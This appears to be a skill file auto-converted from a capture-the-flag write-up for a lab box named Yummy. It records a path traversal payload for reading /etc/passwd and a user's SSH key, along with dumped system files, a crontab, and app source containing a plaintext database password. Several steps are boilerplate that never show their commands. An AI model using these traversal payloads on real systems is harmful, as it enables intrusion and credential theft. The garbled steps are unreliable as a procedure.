---
id: challenge-walkthrough-fd3d20
name: Walkthrough (44ce79)
description: 1,Recon port scan 22/tcp ssh 80/tcp http Caddy httpd From the top-bar of the index page, we can find the login page, register page and dashboard page.And when we make a test account and check the dashboard, there is nothing there. We can use handle the download link http://yummy.htb/reminder/21 by using burpsuite. We find there is a call for GET /export/Yummy_reservation_20241026_130347.ics HTTP/1.1 that would be a Path traversal vulner. the payload would GET /export/../../../../../../etc/passwd HTTP/1.1 So I would want to check id_rsa of user qa , the payload would be GET /export/../../../../
category: misc
triggers: [walkthrough, scripting, ctf 11]
tools: [burpsuite, sqlmap, curl, netcat, file]
artifacts: [.zip]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-a7970d57a5e1
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-a7970d57a5e1.json` (`TECH-F38E35A35F70837E`)
**Source validation:** `imported`

## When to use

- Walkthrough
- scripting
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: dev:x:1000:1000:dev:/home/dev:/bin/bash mysql:x:110:110:MySQL Server,,,:/nonexistent:/bin/false caddy:x:999:988:Caddy web server:/var/lib/caddy:/usr/sbin/nologin postfix:x:111:112::/var/spool/postfix:/usr/sbin/nologin qa:x:1001:1001::/home/qa:/bin/bash

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: :80 { @ip { header_regexp Host ^(\d{1,3}\.){3}\d{1,3}$ } redir @ip http://yummy.<REDACTED_FLAG> reverse_proxy 127.0.0.1:3000 { header_down -Server } }

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the `crontab'
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
# You can also override PATH, but by default, newer versions inherit it from the environment
#PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name command to be executed
17 *	* * *	root	cd / && run-parts --report /etc/cron.hourly
25 6	* * *	root	test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6	* * 7	root	test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6	1 * *	root	test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
#
*/1 * * * * www-data /bin/bash /data/scripts/app_backup.sh
*/15 * * * * mysql /bin/bash /data/scripts/table_cleanup.sh
* * * * * mysql /bin/bash /data/scripts/dbmonitor.sh
```

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: #!/bin/bash cd /var/www /usr/bin/rm backupapp.zip /usr/bin/zip -r backupapp.zip /opt/app

### 5. Documented command 5

Run the documented command 5 and inspect its output.

```bash
/opt/app/app.py
db_config = {
    'host': '127.0.0.1',
    'user': 'chef',
    'password': '3wDo7gSRZIwIHRxZ!',
    'database': 'yummy_db',
    'cursorclass': pymysql.cursors.DictCursor,
    'client_flag': CLIENT.MULTI_STATEMENTS

}
```

### 6. Documented command 6

Run the documented command 6 and inspect its output.

```bash
@app.route('/admindashboard', methods=['GET', 'POST'])
def admindashboard():
        validation = validate_login()
        if validation != "administrator":
            return redirect(url_for('login'))
```

## Placeholders to review

`SHELL`, `CLIENT`, `MULTI_STATEMENTS`, `GET`, `POST`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
